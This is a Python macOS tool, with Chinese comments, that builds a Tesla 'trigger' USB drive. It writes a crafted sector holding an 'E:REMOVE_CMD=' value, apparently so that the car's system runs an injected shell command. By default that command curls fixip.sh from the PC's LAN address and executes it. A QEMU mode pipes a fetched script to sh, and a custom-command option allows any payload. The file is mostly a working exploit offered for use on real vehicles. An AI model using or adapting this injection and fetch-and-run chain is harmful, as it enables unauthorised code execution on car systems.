#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""制作/维护 Tesla REMOVE_CMD 触发 U 盘（macOS）。

原版行为：只写 U 盘「倒数第 2 扇区」(512 字节)，保留盘内其他文件；
写入前备份原扇区、写入后回读校验、失败自动写回。另有「扇区检查 / 恢复原扇区」。

子命令（供 SwiftUI app 调用，输出 JSON）：
  --info                 列出外接物理盘（型号/容量/总扇区/目标 LBA）
  --inspect DEV          只读检查 DEV 的 N-2 扇区（是否含触发命令、十六进制、解码命令）
  --restore DEV [--bak F] 把备份的原扇区写回 DEV（默认最新一份）
  --device DEV --ips "..." [--yes]  只写末 512 字节（需 root）
  --image/--size-mb/--hex  旧造整盘镜像路径（测试用）
"""
import argparse
import subprocess
import sys
import os
import json
import glob
import shutil

import usbdisk
from netinfo import pc_ips


def trigger_cmd(ips, qemu=False):
    if qemu:
        fetch = ' || '.join('curl -fsS -m 8 http://%s:8000/fixip_qemu.sh | sh' % ip for ip in ips)
        return (
            "/usr/bin/systemd-run /bin/sh -c '"
            "for p in /media/*/fixip_qemu.sh /run/media/*/*/fixip_qemu.sh; do "
            "[ -f \"$p\" ] && sh \"$p\" && exit 0; done; "
            "%s'" % fetch
        )
    # 默认模式：100% 保持面向特斯拉真实实车系统的原版官方标准触发命令
    return ("/bin/sh -c 'for H in %s; do "
            "curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; "
            "done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'"
            % ' '.join(ips))


def list_disks():
    out = subprocess.run(['diskutil', 'list', 'external', 'physical'],
                         capture_output=True, text=True).stdout
    nodes = []
    for line in out.splitlines():
        if '/dev/disk' in line:
            tok = line[line.index('/dev/disk'):].split()[0]
            if tok not in nodes:
                nodes.append(tok)
    res = []
    for n in nodes:
        try:
            info = usbdisk.disk_info(n)
            res.append(dict(device=info['node'], model=info['model'],
                            sectors=info['sectors'],
                            size_gb=round(info['total_bytes'] / 1e9, 1),
                            bps=info['bps'], lba=info['sectors'] - 2,
                            writable=info.get('writable', True)))
        except Exception as e:
            res.append(dict(device=n, error=str(e)))
    return res


def inspect(dev, lba=None):
    try:
        info = usbdisk.disk_info(dev)
        if lba is None:
            lba = info['sectors'] - 2
        data = usbdisk.read_sector(dev, lba)
        has_cmd = b'E:REMOVE_CMD=' in data
        cmd = ''
        if has_cmd:
            cmd = data.split(b'E:REMOVE_CMD=', 1)[1].split(b'\n', 1)[0].decode('utf-8', 'replace')
        empty = all(b == 0 for b in data)
        return dict(ok=True, device=info['node'], model=info['model'], lba=lba,
                    total_sectors=info['sectors'], has_cmd=has_cmd, empty=empty,
                    cmd=cmd, hex=' '.join('%02x' % b for b in data[:128]))
    except Exception as e:
        return dict(ok=False, msg=str(e), has_cmd=False, cmd='', empty=False)


def find_backup(dev):
    node = usbdisk.disk_info(dev)['node'].split('/')[-1]
    files = sorted(glob.glob(os.path.join(usbdisk.backup_root(), node + '_LBA*.bak')))
    return files[-1] if files else None


def restore(dev, bak=None):
    path = bak or find_backup(dev)
    if not path or not os.path.exists(path):
        return dict(ok=False, msg='没有找到该盘的扇区备份')
    data = open(path, 'rb').read()
    lba = usbdisk.restore_sector(dev, data)
    return dict(ok=True, lba=lba, backup=path)


def make_tail(dev, ips, yes, qemu=False, custom_cmd=None):
    if not yes:
        return dict(ok=False, msg='需要 --yes 确认')
    try:
        info = usbdisk.disk_info(dev)
        if not info.get('writable', True):
            return dict(ok=False, msg=f'磁盘 {dev} ({info.get("model", "")}) 是只读设备（如光盘或写保护卡），无法写入！请插入正常可读写的普通 U 盘后重试。')
    except Exception as e:
        return dict(ok=False, msg=f'读取磁盘信息失败: {e}')

    cmd_to_write = custom_cmd.strip() if (custom_cmd and custom_cmd.strip()) else trigger_cmd(ips, qemu=qemu)
    if not cmd_to_write:
        return dict(ok=False, msg='触发命令不能为空')
    try:
        sec = usbdisk.build_payload_sector(cmd_to_write.encode())
    except ValueError as e:
        return dict(ok=False, msg=str(e))
    try:
        base = usbdisk._base_disk(dev)
        diskname = base.replace('rdisk', 'disk')
        # 仅在明确开启 QEMU 调试模式时，才同步 QEMU 测试脚本；实车真机模式绝不污染盘内文件
        if qemu:
            for part in [diskname + 's1', diskname]:
                out = subprocess.run(['diskutil', 'info', '/dev/' + part], capture_output=True, text=True).stdout
                for line in out.splitlines():
                    if 'Mount Point:' in line:
                        mp = line.split('Mount Point:', 1)[1].strip()
                        if mp and os.path.isdir(mp):
                            src_qemu = os.path.join(os.path.dirname(__file__), 'fixip_qemu.sh')
                            if os.path.isfile(src_qemu):
                                shutil.copy2(src_qemu, os.path.join(mp, 'fixip_qemu.sh'))
                            break
        subprocess.run(['diskutil', 'unmountDisk', 'force', '/dev/' + diskname], capture_output=True)
    except Exception:
        pass
    try:
        r = usbdisk.write_tail(dev, cmd_to_write.encode())
        return dict(ok=True, lba=r['lba'], backup=r['backup'],
                    model=r['info']['model'], sectors=r['info']['sectors'],
                    mode='qemu' if qemu else 'real_car',
                    cmd=cmd_to_write)
    except PermissionError as e:
        return dict(ok=False, msg=f'需要管理员/完全磁盘访问权限写盘 ({e})')
    except Exception as e:
        return dict(ok=False, msg=str(e))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--info', action='store_true')
    ap.add_argument('--inspect', metavar='DEV')
    ap.add_argument('--restore', metavar='DEV')
    ap.add_argument('--bak')
    ap.add_argument('--device', metavar='DEV')
    ap.add_argument('--ips', default=None)
    ap.add_argument('--yes', action='store_true')
    ap.add_argument('--qemu', action='store_true', help='针对 QEMU 虚拟化环境的专用模式（默认面向真实特斯拉实车系统）')
    ap.add_argument('--cmd', default=None, help='自定义写入扇区的触发命令 (E:REMOVE_CMD)')
    ap.add_argument('--image', metavar='IMG')
    ap.add_argument('--size-mb', type=int, default=64)
    ap.add_argument('--hex', action='store_true')
    ap.add_argument('--lba', type=int, default=None)
    a = ap.parse_args()

    if a.info:
        print(json.dumps(list_disks(), ensure_ascii=False)); return
    if a.inspect:
        print(json.dumps(inspect(a.inspect, a.lba), ensure_ascii=False)); return
    if a.restore:
        print(json.dumps(restore(a.restore, a.bak), ensure_ascii=False)); return
    if a.device:
        ips = a.ips.split() if a.ips else pc_ips()
        print(json.dumps(make_tail(a.device, ips, a.yes, qemu=a.qemu, custom_cmd=a.cmd), ensure_ascii=False)); return

    # 旧造镜像路径（测试/离线）
    ips = a.ips.split() if a.ips else pc_ips()
    if not ips:
        sys.exit('[!] 没找到局域网 IP')
    sec = usbdisk.build_payload_sector(trigger_cmd(ips).encode())
    if a.hex:
        usbdisk.dump_hex(sec); return
    img = a.image or 'tesla_trigger.img'
    usbdisk.make_image(img, a.size_mb, sec, b'TESLACAM')
    print('[+] 镜像已生成: %s' % img)


if __name__ == '__main__':
    main()
